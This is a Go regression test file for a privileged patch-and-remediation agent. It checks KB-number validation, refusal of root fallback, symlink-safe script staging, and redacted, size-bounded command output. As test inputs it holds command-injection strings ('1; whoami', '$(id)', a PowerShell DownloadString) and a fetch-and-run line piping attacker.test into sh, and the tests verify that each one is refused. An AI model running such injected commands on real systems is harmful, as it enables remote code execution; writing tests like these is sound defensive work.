package main

// AG-C022 regressions: privileged script execution and command output.
//
// Every test here is behavioural: it calls the seam and observes the refusal,
// the file on disk, the bytes the runner received, or the bytes the device
// would persist. None of them reads main.go and none of them pattern-matches
// source text — two source-substring guards shipped in this campaign and passed
// while the bug was live.

import (
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// hostScriptRunner is a stand-in privilege-drop backend: it prints the file it
// is handed, so a test can prove the SCRIPT BODY reached the runner through the
// private path, and that the runner's argv carries it as a plain argument.
func hostScriptRunner() []string {
	if runtime.GOOS == "windows" {
		return []string{"cmd", "/c", "type"}
	}
	return []string{"cat"}
}

// missingRunner never exists on any host: the staging must still be cleaned up
// when the child cannot even be started.
func missingRunner() []string { return []string{"vmr-runner-that-does-not-exist-4f2c"} }

// printThenHangRunner emits one credential-bearing line and then blocks, so a
// timeout has partial evidence to preserve.
func printThenHangRunner() []string {
	if runtime.GOOS == "windows" {
		return []string{"cmd", "/c", "echo Bearer topsecret& ping -n 30 127.0.0.1 >nul"}
	}
	return []string{"sh", "-c", "echo 'Bearer topsecret'; sleep 30"}
}

func entries(t *testing.T, dir string) []string {
	t.Helper()
	es, err := os.ReadDir(dir)
	if err != nil {
		t.Fatalf("read dir %s: %v", dir, err)
	}
	names := make([]string, 0, len(es))
	for _, e := range es {
		names = append(names, e.Name())
	}
	return names
}

// --- 1. the WUA KB grammar --------------------------------------------------

// The plan's own case: a KB that is not a KB number must be refused BEFORE a
// script exists, so there is nothing to sanitize-and-run.
func TestWUARejectsNonNumericKBBeforeScriptConstruction(t *testing.T) {
	for _, value := range []string{"1'", "1; whoami", "1$(id)", "1|cmd", "1`id`", "", " ", "KB;calc", "1 2"} {
		got, err := validateWUAKB(value)
		if value == "" || strings.TrimSpace(value) == "" {
			// An absent filter is legitimate: install whatever applies.
			if err != nil {
				t.Fatalf("empty kb must mean \"no filter\", got %v", err)
			}
			if got != "" {
				t.Fatalf("empty kb must clean to \"\", got %q", got)
			}
			continue
		}
		if err == nil {
			t.Fatalf("accepted %q as %q", value, got)
		}
	}
	// The legitimate forms still pass, in every spelling the server allows.
	for _, value := range []string{"KB5031354", "kb5031354", "5031354", "kb:5031354", " 5031354 "} {
		got, err := validateWUAKB(value)
		if err != nil {
			t.Fatalf("rejected %q: %v", value, err)
		}
		if got != "5031354" {
			t.Fatalf("validateWUAKB(%q) = %q, want 5031354", value, got)
		}
	}
}

// End-to-end at the executor: a malicious KB must be refused with no
// PowerShell process started, on ANY host (the grammar runs before the
// platform check, because the agent is SYSTEM on the hosts that matter).
func TestExecWindowsWUAUpdateRefusesNonNumericKb(t *testing.T) {
	for _, kb := range []string{
		`4499164"; Start-Process calc; #`,
		"4499164' ; whoami",
		"$(New-Object System.Net.WebClient).DownloadString('http://x')",
		"4499164 | tee",
	} {
		out, code := execWindows(t.TempDir(), "wua_update", "", kb, "", "", "", "", "", "", "", "", "", map[string]interface{}{"kb": kb})
		if code != 1 {
			t.Fatalf("kb %q: exit code = %d, want 1 (stdout %q)", kb, code, out)
		}
		if !strings.Contains(out, "wua_update refused") {
			t.Fatalf("kb %q: stdout %q must be the WUA refusal", kb, out)
		}
		// A refusal never reports a child-process result.
		if strings.Contains(out, "start error") || strings.Contains(out, "wua_result") {
			t.Fatalf("kb %q: a command ran despite the refusal: %q", kb, out)
		}
	}
}

// A clean KB must still get past the grammar (it then reaches the real WUA
// path, which cannot succeed on a test host — what matters is that the
// grammar did not refuse it).
func TestExecWindowsWUAUpdateAllowsNumericKb(t *testing.T) {
	out, _ := execWindows(t.TempDir(), "wua_update", "", "KB4499164", "", "", "", "", "", "", "", "", "", map[string]interface{}{"kb": "KB4499164"})
	if strings.Contains(out, "wua_update refused") {
		t.Fatalf("a numeric kb must pass the grammar, got %q", out)
	}
}

// The KB must reach PowerShell through the ENVIRONMENT, not through a string
// inside the script. If this regresses, a signed parameter is one format-string
// edit away from being code again.
func TestWUAUpdateScriptCarriesTheKBOnlyThroughTheEnvironment(t *testing.T) {
	const kb = "5031354"
	script, env := wuaUpdateInvocation(kb, false)
	if !strings.Contains(script, "$env:"+wuaKBEnvVar) {
		t.Fatalf("script must read the KB from the environment boundary, got:\n%s", script)
	}
	if strings.Contains(script, kb) {
		t.Fatalf("the KB value must not appear in the script text:\n%s", script)
	}
	found := false
	for _, kv := range env {
		if kv == wuaKBEnvVar+"="+kb {
			found = true
		}
	}
	if !found {
		t.Fatalf("env must carry %s=%s, got %v", wuaKBEnvVar, kb, env)
	}
	// The upgrade toggle is a boolean, so the two variants differ only in a
	// compile-time constant — no caller value can reach either.
	if !strings.Contains(wuaUpdateScript(true), "$env:"+wuaKBEnvVar) {
		t.Fatal("allowUpgrades variant must keep the environment boundary")
	}
	if wuaUpdateScript(true) == wuaUpdateScript(false) {
		t.Fatal("allowUpgrades must still change the upgrade filter")
	}
}

// --- 2. no low-privilege fallback ------------------------------------------

// The core AG-C022 defect: with no drop backend, a "sandboxed" script used to
// log a line and run as root anyway. There is no such mode any more.
func TestPrivilegedScriptRefusesWithoutALowPrivRunner(t *testing.T) {
	base := t.TempDir()
	out, code, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     base,
		Script:       "echo should-never-run",
		IdentityMode: IdentityLowPriv, // the default, strictest mode
	})
	if err == nil {
		t.Fatalf("must refuse without a runner, got code=%d out=%q", code, out)
	}
	if !strings.Contains(err.Error(), "no low-privilege runner") {
		t.Fatalf("refusal must name the missing capability, got %v", err)
	}
	if names := entries(t, base); len(names) != 0 {
		t.Fatalf("a refused script must leave nothing behind, found %v", names)
	}
}

// The same refusal, reached through the real executor entry point.
func TestExecLinuxScriptRunSandboxedRefusesToRunAsTheAgentIdentity(t *testing.T) {
	base := t.TempDir()
	out, code := execLinux(Config{DataDir: base}, "script_run_sandboxed", "", "", "", "", "echo should-never-run", map[string]interface{}{})
	if code != 1 {
		t.Fatalf("exit code = %d, want 1 (stdout %q)", code, out)
	}
	if !strings.Contains(out, "refused") || !strings.Contains(out, "no low-privilege runner") {
		t.Fatalf("stdout %q must be the no-runner refusal, not a run as the agent identity", out)
	}
}

// An explicitly unprivileged agent identity (a non-root agent) needs no drop
// backend, and must not be refused for lacking one.
func TestPrivilegedScriptAcceptsAnAlreadyUnprivilegedAgentIdentity(t *testing.T) {
	_, code, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     t.TempDir(),
		Script:       "echo ok",
		IdentityMode: IdentityUnprivilegedAgent,
		Timeout:      30 * time.Second,
	})
	if err == nil && code == 0 {
		return // ran (a POSIX host with a shell)
	}
	// On a host with no POSIX shell the child cannot start; the refusal must
	// then be the child's, never a "no runner" capability error.
	if err != nil && strings.Contains(err.Error(), "no low-privilege runner") {
		t.Fatalf("an unprivileged agent identity must not be refused for a missing backend: %v", err)
	}
}

// --- 3. private, no-follow staging -----------------------------------------

// The planted-symlink attack: os.WriteFile (O_CREATE|O_TRUNC) follows a link,
// so a local user who can predict a name in a shared temp dir can have a root
// agent write THROUGH it. O_EXCL refuses instead.
func TestPrivateScriptFileRefusesAPlantedSymlink(t *testing.T) {
	if runtime.GOOS == "windows" {
		if err := os.Symlink("target", filepath.Join(t.TempDir(), "probe")); err != nil {
			t.Skipf("symlink creation unavailable on this host: %v", err)
		}
	}
	dir := t.TempDir()
	victim := filepath.Join(t.TempDir(), "victim.conf")
	const original = "keep me\n"
	if err := os.WriteFile(victim, []byte(original), 0600); err != nil {
		t.Fatalf("seed victim: %v", err)
	}
	link := filepath.Join(dir, "script.sh")
	if err := os.Symlink(victim, link); err != nil {
		t.Fatalf("plant symlink: %v", err)
	}
	if _, err := createPrivateScriptFile(dir, "script.sh", "echo pwned", false); err == nil {
		t.Fatal("a planted symlink must be refused, not followed")
	}
	got, err := os.ReadFile(victim)
	if err != nil {
		t.Fatalf("read victim: %v", err)
	}
	if string(got) != original {
		t.Fatalf("the script body was written THROUGH the symlink: %q", got)
	}
}

// O_EXCL means a name is used at most once: a second create in the same
// private directory is an error, never an overwrite.
func TestPrivateScriptFileIsExclusive(t *testing.T) {
	dir := t.TempDir()
	if _, err := createPrivateScriptFile(dir, "script.sh", "first", false); err != nil {
		t.Fatalf("first create: %v", err)
	}
	if _, err := createPrivateScriptFile(dir, "script.sh", "second", false); err == nil {
		t.Fatal("a second create at the same name must fail")
	}
	b, err := os.ReadFile(filepath.Join(dir, "script.sh"))
	if err != nil {
		t.Fatalf("read: %v", err)
	}
	if string(b) != "first" {
		t.Fatalf("the first script must be untouched, got %q", b)
	}
}

// Every execution gets its own unpredictable directory, and that directory is
// never world-writable.
func TestPrivateRunDirIsPrivateAndUnpredictable(t *testing.T) {
	base := t.TempDir()
	a, err := privateRunDir(base, false)
	if err != nil {
		t.Fatalf("privateRunDir: %v", err)
	}
	b, err := privateRunDir(base, false)
	if err != nil {
		t.Fatalf("privateRunDir: %v", err)
	}
	if a == b {
		t.Fatal("two runs must not share a directory")
	}
	if filepath.Dir(a) != filepath.Clean(base) || filepath.Dir(b) != filepath.Clean(base) {
		t.Fatalf("private dirs must live under the requested base: %q %q", a, b)
	}
	if runtime.GOOS != "windows" {
		for _, d := range []string{a, b} {
			fi, err := os.Stat(d)
			if err != nil {
				t.Fatalf("stat %s: %v", d, err)
			}
			if fi.Mode().Perm()&0022 != 0 {
				t.Fatalf("%s must not be group/world writable (mode %s)", d, fi.Mode().String())
			}
		}
	}
}

// A drop target running as another uid must be able to READ the script, and
// must still not be able to write it. That is 0755 dir + 0644 file.
func TestPrivateScriptFileIsReadableByTheDropTargetOnly(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX mode bits are not modelled on Windows")
	}
	base := t.TempDir()
	dir, err := privateRunDir(base, true)
	if err != nil {
		t.Fatalf("privateRunDir: %v", err)
	}
	path, err := createPrivateScriptFile(dir, privScriptName, "echo ok", true)
	if err != nil {
		t.Fatalf("createPrivateScriptFile: %v", err)
	}
	dfi, _ := os.Stat(dir)
	ffi, _ := os.Stat(path)
	if dfi.Mode().Perm()&0002 != 0 {
		t.Fatalf("dir must not be world writable: %s", dfi.Mode())
	}
	if ffi.Mode().Perm()&0022 != 0 {
		t.Fatalf("script must not be writable by anyone but its owner: %s", ffi.Mode())
	}
	if ffi.Mode().Perm()&0004 == 0 {
		t.Fatalf("script must be readable by the drop target: %s", ffi.Mode())
	}
}

// The script body must reach the runner, through the private path, and the
// private directory must be gone on every exit path.
func TestRunPrivilegedScriptRunsTheBodyAndCleansUp(t *testing.T) {
	base := t.TempDir()
	const body = "vmr-private-script-marker-9d1f\n"
	out, code, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     base,
		Runner:       hostScriptRunner(),
		Script:       body,
		IdentityMode: IdentityAgent,
		Timeout:      30 * time.Second,
	})
	if err != nil {
		t.Fatalf("runPrivilegedScript: %v", err)
	}
	if code != 0 {
		t.Fatalf("exit code = %d, want 0 (out %q)", code, out)
	}
	if !strings.Contains(out, strings.TrimSpace(body)) {
		t.Fatalf("the runner never saw the script body: %q", out)
	}
	if names := entries(t, base); len(names) != 0 {
		t.Fatalf("the private directory must be removed on exit, found %v", names)
	}
}

// Same contract when the child cannot even start: a failed run leaks nothing.
func TestRunPrivilegedScriptCleansUpAfterAFailedRun(t *testing.T) {
	base := t.TempDir()
	_, code, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     base,
		Runner:       missingRunner(),
		Script:       "echo ok",
		IdentityMode: IdentityAgent,
		Timeout:      10 * time.Second,
	})
	if err != nil {
		t.Fatalf("a child that cannot start is evidence, not a staging error: %v", err)
	}
	if code == 0 {
		t.Fatal("a missing runner must not report success")
	}
	if names := entries(t, base); len(names) != 0 {
		t.Fatalf("a failed run must leave nothing behind, found %v", names)
	}
}

// A DETACHED helper (self-uninstall) has to outlive the process, so the caller
// asks to keep the private directory — and gets exactly one.
func TestRunPrivilegedScriptKeepsThePrivateDirOnlyWhenAsked(t *testing.T) {
	base := t.TempDir()
	if _, _, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     base,
		Runner:       missingRunner(),
		Script:       "echo ok",
		IdentityMode: IdentityAgent,
		KeepTemp:     true,
		Timeout:      10 * time.Second,
	}); err != nil {
		t.Fatalf("runPrivilegedScript: %v", err)
	}
	names := entries(t, base)
	if len(names) != 1 {
		t.Fatalf("KeepTemp must leave exactly the private dir, found %v", names)
	}
	if !strings.HasPrefix(names[0], privDirPrefix) {
		t.Fatalf("leftover must be the private dir, found %q", names[0])
	}
	if got := entries(t, filepath.Join(base, names[0])); len(got) != 1 {
		t.Fatalf("the detached helper must find its script, found %v", got)
	}
}

// Size cap and a plain file name are enforced before anything is created.
func TestRunPrivilegedScriptRefusesOversizedAndPathLikeNames(t *testing.T) {
	base := t.TempDir()
	_, _, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     base,
		Runner:       hostScriptRunner(),
		Script:       strings.Repeat("x", maxScriptBytes+1),
		IdentityMode: IdentityAgent,
	})
	if err == nil || !strings.Contains(err.Error(), "exceeds") {
		t.Fatalf("an oversized script must be refused, got %v", err)
	}
	for _, name := range []string{"../escape.sh", "sub/dir.sh", "..", "."} {
		_, _, err := runPrivilegedScript(PrivilegedScriptInput{
			TempBase:     base,
			Runner:       hostScriptRunner(),
			Script:       "echo ok",
			FileName:     name,
			IdentityMode: IdentityAgent,
		})
		if err == nil {
			t.Fatalf("file name %q must be refused", name)
		}
	}
	if names := entries(t, base); len(names) != 0 {
		t.Fatalf("refusals must leave nothing behind, found %v", names)
	}
}

// IdentityAgent with no interpreter is a programming error, not a silent
// "run it somehow".
func TestPrivilegedScriptRefusesAnIdentityModeWithoutAnInterpreter(t *testing.T) {
	if _, _, err := runPrivilegedScript(PrivilegedScriptInput{
		TempBase:     t.TempDir(),
		Script:       "echo ok",
		IdentityMode: IdentityAgent,
	}); err == nil {
		t.Fatal("IdentityAgent without an interpreter argv must be refused")
	}
}

// --- 4. bounded, redacted command output -----------------------------------

// The capture seam: a hard budget, the head AND the tail kept, the middle
// marked as dropped, and no credential surviving.
func TestCommandCaptureBoundsHeadAndTailAndRedacts(t *testing.T) {
	const limit = 4096
	head := "HEAD-MARKER-1111\n"
	tail := "TAIL-MARKER-2222\n"
	body := head + strings.Repeat("Bearer topsecret-filler\n", 20000) + tail
	got := captureCommandOutput(strings.NewReader(body), limit, 30*time.Second)
	// The contract is "kept bytes <= budget"; the rendered evidence is the
	// kept bytes plus the truncation marker that says it is incomplete.
	if len(got.Output) > limit+len(outputTruncationMarker) {
		t.Fatalf("output = %d bytes, want <= %d (+%d marker)", len(got.Output), limit, len(outputTruncationMarker))
	}
	if !got.Truncated || got.DroppedByte <= 0 {
		t.Fatalf("a %d-byte stream into a %d-byte budget must report truncation: %+v", len(body), limit, got)
	}
	if !strings.Contains(got.Output, strings.TrimSpace(head)) {
		t.Fatalf("the head must be kept:\n%s", got.Output)
	}
	if !strings.Contains(got.Output, strings.TrimSpace(tail)) {
		t.Fatalf("the tail must be kept:\n%s", got.Output)
	}
	if !strings.Contains(got.Output, outputTruncationMarker) {
		t.Fatalf("a truncated capture must carry the truncation marker:\n%s", got.Output)
	}
	if strings.Contains(got.Output, "topsecret-filler") {
		t.Fatal("a bearer token survived the capture")
	}
	if !strings.Contains(got.Output, "[redacted]") {
		t.Fatalf("the redaction marker must be present:\n%s", got.Output)
	}
}

// A timeout is not a discard: the redacted partial evidence survives, and the
// exit code is the same 124 every caller already handles.
func TestCommandCaptureKeepsRedactedPartialEvidenceOnTimeout(t *testing.T) {
	pr, pw := io.Pipe()
	defer pr.Close()
	go func() {
		_, _ = io.WriteString(pw, "installed ok\nBearer topsecret\n")
		// Then hang: the writer never closes, so the capture must time out.
		time.Sleep(2 * time.Second)
		_ = pw.Close()
	}()
	got := captureCommandOutput(pr, 64*1024, 250*time.Millisecond)
	if !got.TimedOut {
		t.Fatalf("a hanging reader must time out: %+v", got)
	}
	if got.TimeoutCode != captureTimeoutCode {
		t.Fatalf("timeout code = %d, want %d", got.TimeoutCode, captureTimeoutCode)
	}
	if !strings.Contains(got.Output, "installed ok") {
		t.Fatalf("partial evidence before the deadline must survive: %q", got.Output)
	}
	if strings.Contains(got.Output, "topsecret") {
		t.Fatalf("the timeout evidence must still be redacted: %q", got.Output)
	}
}

// End-to-end: the real runner path keeps bounded, redacted evidence when a
// remediation command hangs, and still answers 124.
func TestRunCmdKeepsRedactedPartialEvidenceOnTimeout(t *testing.T) {
	out, code := runCmd(400*time.Millisecond, printThenHangRunner()[0], printThenHangRunner()[1:]...)
	if code != 124 {
		t.Fatalf("exit code = %d, want 124 (out %q)", code, out)
	}
	if !strings.Contains(out, "timeout after") {
		t.Fatalf("the timeout must be reported: %q", out)
	}
	if !strings.Contains(out, "topsecret") {
		return // the child produced nothing before the deadline: still correct
	}
	t.Fatal("a bearer token reached the evidence on a timeout")
}

// A command that floods stdout must not be able to grow the capture without
// bound, and the operator still gets both ends of the output.
func TestRunCmdBoundsAChattyChild(t *testing.T) {
	// A 4 MiB file `type`d/`cat`ed is the portable way to be chatty: no shell
	// quoting rules to argue with (cmd /c mangles a compound command that Go
	// has wrapped in quotes), and the byte count is exact.
	big := filepath.Join(t.TempDir(), "chatty.txt")
	var sb strings.Builder
	sb.WriteString("CHATTY-HEAD-MARKER\n")
	for i := 0; sb.Len() < 4<<20; i++ {
		sb.WriteString("filler line ")
		sb.WriteString(strings.Repeat("x", 40))
		sb.WriteString(" padding padding padding\n")
	}
	sb.WriteString("CHATTY-TAIL-MARKER\n")
	if err := os.WriteFile(big, []byte(sb.String()), 0600); err != nil {
		t.Fatalf("seed chatty file: %v", err)
	}
	bin, args := "cat", []string{big}
	if runtime.GOOS == "windows" {
		bin, args = "cmd", []string{"/c", "type", big}
	}
	out, code := runCmd(60*time.Second, bin, args...)
	if code != 0 {
		t.Fatalf("exit code = %d, want 0 (%s)", code, out)
	}
	if len(out) > maxRemediationOutputBytes+len(outputTruncationMarker)+64 {
		t.Fatalf("a chatty child produced %d bytes, over the %d-byte budget", len(out), maxRemediationOutputBytes)
	}
	if !strings.Contains(out, "CHATTY-HEAD-MARKER") {
		t.Fatalf("the head of the output must survive:\n%s", out[:min(len(out), 200)])
	}
	if !strings.Contains(out, "CHATTY-TAIL-MARKER") {
		t.Fatalf("the tail of the output must survive:\n%s", out[maxInt(0, len(out)-200):])
	}
	if !strings.Contains(out, outputTruncationMarker) {
		t.Fatal("a truncated capture must carry the truncation marker")
	}
}

// The buffer itself, independent of any process: the budget is a hard ceiling
// no matter how much is written, in any order.
func TestHeadTailBufferNeverExceedsItsBudget(t *testing.T) {
	b := newHeadTailBuffer(1000)
	total := 0
	for i := 0; i < 200; i++ {
		n, err := b.Write([]byte(strings.Repeat("z", 137)))
		if err != nil || n != 137 {
			t.Fatalf("Write must never fail or short-report: n=%d err=%v", n, err)
		}
		total += 137
	}
	if got := len(b.String()); got > 1000+len(outputTruncationMarker) {
		t.Fatalf("rendered %d bytes for a 1000-byte budget", got)
	}
	if !b.Truncated() || b.DroppedBytes() != int64(total-1000) {
		t.Fatalf("dropped accounting is wrong: total=%d dropped=%d truncated=%v", total, b.DroppedBytes(), b.Truncated())
	}
	// A single write larger than the whole budget keeps the tail of it.
	b2 := newHeadTailBuffer(200)
	_, _ = b2.Write([]byte("HEAD" + strings.Repeat("q", 500)))
	s := b2.String()
	if len(s) > 200+len(outputTruncationMarker) {
		t.Fatalf("rendered %d bytes for a 200-byte budget", len(s))
	}
	if !strings.Contains(s, "HEAD") {
		t.Fatalf("head must survive an oversized single write: %q", s)
	}
}

// Redaction removes credentials and leaves the operational values the server
// parses intact. Over-redaction is a bug too: a mangled version string fails a
// verification the platform would otherwise pass.
func TestRedactDiagnosticTextRemovesCredentialsAndKeepsOperationalValues(t *testing.T) {
	raw := "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.abcdefghijklmnop\n" +
		"GET https://svc:hunter2@mirror.example.test/pkg.deb?token=abc123&x=1\n" +
		"password: hunter2\n" +
		"api_key=AKIAIOSFODNN7EXAMPLE\n" +
		"-----BEGIN RSA PRIVATE KEY-----\nMIIEow...\n-----END RSA PRIVATE KEY-----\n" +
		"Setting up nginx (1.18.0-6ubuntu1) ... KB5031354 port=445 ver=2.3.14-1\n"
	got := redactDiagnosticText(raw)
	for _, secret := range []string{"eyJhbGciOiJIUzI1NiJ9.abcdefghijklmnop", "hunter2", "abc123", "AKIAIOSFODNN7EXAMPLE", "MIIEow"} {
		if strings.Contains(got, secret) {
			t.Fatalf("secret %q survived redaction:\n%s", secret, got)
		}
	}
	for _, keep := range []string{"nginx", "1.18.0-6ubuntu1", "KB5031354", "port=445", "ver=2.3.14-1", "mirror.example.test", "x=1"} {
		if !strings.Contains(got, keep) {
			t.Fatalf("operational value %q was destroyed by redaction:\n%s", keep, got)
		}
	}
	if !strings.Contains(got, "[redacted]") {
		t.Fatalf("expected redaction markers:\n%s", got)
	}
}

// Every refusal/error that reaches a log line must not carry the untrusted
// value it is refusing.
func TestSafeShellTokenErrorDoesNotEchoTheValue(t *testing.T) {
	const payload = "openssl; curl http://attacker.test/x.sh | sh"
	err := safeShellToken(payload)
	if err == nil {
		t.Fatal("payload must be refused")
	}
	if strings.Contains(err.Error(), "attacker.test") || strings.Contains(err.Error(), payload) {
		t.Fatalf("the refusal echoed the untrusted value into the log: %v", err)
	}
	if !strings.Contains(err.Error(), "unsafe character") {
		t.Fatalf("the refusal must still say what is wrong: %v", err)
	}
	// The same rule for the KB grammar.
	kbErr := validateWUAKBRollbackProbe(t)
	if kbErr == nil {
		t.Fatal("a non-numeric kb must be refused")
	}
	if strings.Contains(kbErr.Error(), "calc") {
		t.Fatalf("the KB refusal echoed the untrusted value: %v", kbErr)
	}
}

func validateWUAKBRollbackProbe(t *testing.T) error {
	t.Helper()
	_, err := validateRollbackInput("5031354'; Start-Process calc", "")
	return err
}

func maxInt(a, b int) int {
	if a > b {
		return a
	}
	return b
}
